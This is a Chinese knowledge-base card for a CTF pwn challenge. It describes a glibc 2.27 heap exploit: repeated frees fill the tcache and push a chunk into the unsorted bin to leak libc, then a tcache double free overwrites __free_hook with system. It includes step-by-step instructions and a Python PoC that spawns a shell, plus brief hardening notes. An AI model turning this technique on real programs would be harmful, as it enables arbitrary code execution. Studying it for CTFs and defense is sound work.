---
id: ctf-pwn-glibc227-tcache-fill-same-chunk-unsorted-show-leak-freehook
title: glibc 2.27 重复 free 同一 0x100 块 8 次：前 7 次填满 tcache、第 8 次落 unsorted bin，再从 tcache 弹出该块 show 读 main_arena 泄 libc；随后 0x50 块 double free 毒化 tcache 改 __free_hook=system
type: scenario
domain: ctf
path: ctf/pwn
technique: glibc227-tcache-fill-same-chunk-unsorted-show-leak-tcache-dup-freehook
tags:
- pwn
- ctf
- heap
- glibc-2.27
- tcache
- unsorted-bin
- double-free
- libc-leak
- free-hook
- system
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1302
  verified_at: '2026-12-15T11:43:56+08:00'
  notes: 已对照原文 pwn6 exp 核对：原文自述 libc 为 glibc2.27；new(0x18)/new(0x100)x2、free(0)、for 8 次 free(1)、new(0x100) 从 tcache 弹出、show(3) 读 main_arena、libc.address = leak-88-8-0x10-__malloc_hook、0x50 三块 free(4) 两次 tcache dup、new(0x50,p64(free_hook))/'/bin/sh'/p64(system)、free(7) 触发均一致。dedup 唯一自身 exact 重复 + 2 个 likely_duplicate（tcache-tear BSS 假 large 块 0.9287、stdout 毒化泄 0.9231）——二者泄漏路径分别为 BSS 伪造/伪 FILE stdout，本卡为同块 8 次 free 溢出入 unsorted 后 show 直读，触发与 PoC 不同，append_scenario 判 new 成立。无 sources 字段；无比赛名；domain=ctf=path 首段；无受影响版本（glibc2.27 为题目环境）；未复跑。
url: /docs/ctf/pwn/ctf-pwn-glibc227-tcache-fill-same-chunk-unsorted-show-leak-freehook/
draft: false
kb_aliases:
- tcache 填满后第 8 次 free 进 unsorted
- 同 chunk 重复 free 泄漏 main_arena
- show 读 unsorted fd 泄 libc
- tcache double free free_hook system
- glibc 2.27 tcache 溢出泄漏
---

## 一句话结论

glibc 2.27（tcache 无 double-free key 校验）堆菜单题：对同一个 0x100 请求大小的 chunk 连续 `free` 8 次——前 7 次因 tcache 上限被重复塞入 tcache，第 8 次落入 unsorted bin 并在 chunk 写入 `main_arena` 指针；此时 `new(0x100)` 从 tcache 弹出同一块，`show` 直接读出该 `main_arena` 指针（`libc.address = leak - 88 - 8 - 0x10 - libc.sym["__malloc_hook"]`）泄漏 libc；随后对 0x50 块 `free` 两次做 tcache dup，毒化 fd 到 `__free_hook`，用 malloc 写入 `p64(system)`，free 内容 `/bin/sh` 的块触发 `system("/bin/sh")`。

## 原理

- **同一 chunk 重复 free 8 次**：2.27 的 `tcache_put` 不校验 chunk 是否已在 tcache 中（无 `e->key`）。同一 pointer 连续 free：第 1–7 次进入 `tcache->entries[tc_idx]`（count 递增到 7），第 8 次因 `counts[tc_idx] == 7` 不再入 tcache，转入 `_int_free`；请求 0x100 → chunk size 0x110 > `global_max_fast(0x80)`，进入 unsorted bin（`fd/bk = main_arena+…`）。
- **再从 tcache 弹出读泄漏**：此时 tcache 链头仍指向该 chunk，`new(0x100)` 就从 tcache 返回它；`show` 输出其前 8 字节即 unsorted fd → main_arena 地址。原文 exp 换算：`libc.address = u64(leak6) - 88 - 8 - 0x10 - libc.sym["__malloc_hook"]`（88/8/0x10 是该 libc 版本 unsorted fd 到 main_arena/__malloc_hook 的相对偏移，换 libc 需重算）。
- **tcache double free 改 free_hook**：再申请 3 个 0x50 块（4/5/6）；`free(4); free(4)` 同一块两次进入 tcache；`new(0x50, p64(__free_hook))` 写该块 fd → 下一次 malloc 返回 `__free_hook`；`new(0x50, "/bin/sh\x00")`；`new(0x50, p64(system))` 把 `__free_hook` 写成 `system`；`free(7)`（指向 `/bin/sh` 的块）触发 `system`。
- **为什么成立**：2.27 tcache 的“无 key 校验 + counts 上限 7”使得同一个块的重复 free 在填满 tcache 后自然落到 unsorted bin，一个泄漏通道不需要额外 UAF/edit 就能拿到 main_arena；随后的 double free 顺理成章做 tcache poisoning。

## 触发条件

- glibc 2.27 环境（tcache 无 `e->key` 校验；存在可写 `__free_hook`）。
- 程序允许对同一 index 重复 `free`（free 后不清空指针或重复释放不检查）。
- 有 show 输出能力可读取已释放 chunk 内容；libc 版本已知（换算偏移）。
- 可 malloc 0x100 与 0x50 两档大小；有可放 `/bin/sh` 的块。

## 利用步骤

1. `new(0x18,...)`（小块 0）、`new(0x100,...)`（1）、`new(0x100,...)`（2）。
2. `free(0)`；对 index 1 连续 `free(1)` 8 次：第 8 次进入 unsorted bin。
3. `new(0x100, ...)` 得到 tcache 里的块（3）；`show(3)` 读 `main_arena` 指针 → 按原文公式算 libc 基址、`__free_hook`、`system`。
4. 申请 3 个 0x50 块（4/5/6）；`free(4); free(4)`（tcache dup）。
5. `new(0x50, p64(__free_hook))`（毒化 fd）；`new(0x50, "/bin/sh\x00")`；`new(0x50, p64(system))` 写 `__free_hook=system`。
6. `free(7)`（内容 `/bin/sh`）触发 `system("/bin/sh")`。

## PoC

```python
# 原文 exp 关键片段（glibc 2.27）
new(0x18, "a"*8, "b"*8)
new(0x100, "a"*8, "b"*8)
new(0x100, "a"*8, "b"*8)
free(0)
for x in range(8):
    free(1)                       # 前 7 次 tcache，第 8 次 unsorted
new(0x100, "c"*8, "d"*8)          # 3: 从 tcache 弹出同一块
show(3); ru("c"*8)
libc.address = u64(p.recv(6).ljust(8, "\x00")) - 88 - 8 - 0x10 - libc.sym["__malloc_hook"]
free_hook, system = libc.sym["__free_hook"], libc.sym["system"]

new(0x50, "a"*8, "b"*8)           # 4
new(0x50, "a"*8, "b"*8)
new(0x50, "a"*8, "b"*8)
free(4); free(4)                  # tcache double free
new(0x50, p64(free_hook), "b"*8)  # 毒化 fd → __free_hook
new(0x50, "/bin/sh\x00", "b"*8)
new(0x50, p64(system), "b"*8)     # __free_hook = system
free(7)
```

## 变体与关联

- 相似手法已验证卡：[[ctf-pwn-glibc227-tcache-dup-stdout-leak-freehook-system]]（tcache dup + stdout 部分覆写泄 libc）、[[binary-pwn-heap-glibc227-realloc-menu-tcache-fill-unsorted-stdout-partial-overwrite-freehook-onegadget]]（重复 free 填满 tcache 后 partial overwrite stdout 泄漏）。
- 计数伪造类：[[binary-pwn-heap-glibc227-tcache-counts-force-unsorted-leak-freehook-onegadget]]（改 tcache counts=7 强制 unsorted）。
- 变体：填满 tcache 用 7 个不同块（需要 7 个分配）；unsorted 泄漏后可直接打 `__malloc_hook`/`__realloc_hook` one_gadget；2.29+ 有 key 校验 double free 受限。
- 边界：glibc 2.29 起 tcache 增加 key 校验、2.32 起增加 safe-linking、2.34 移除 `__free_hook`。

## 检测与防御

- 加固：free 后置空指针；对同一 chunk 重复 free 做校验（2.29+ tcache key）；升级 libc 到 2.32+（safe-linking）/2.34+（无 hooks）。
- 分析特征：程序 free 不检查/不清空；可连续 free 同一 index；glibc 2.27。
- 观念：tcache 满 7 后的“溢出” free 会成为 unsorted bin 泄漏入口，show 能力仍在即直接泄 libc。
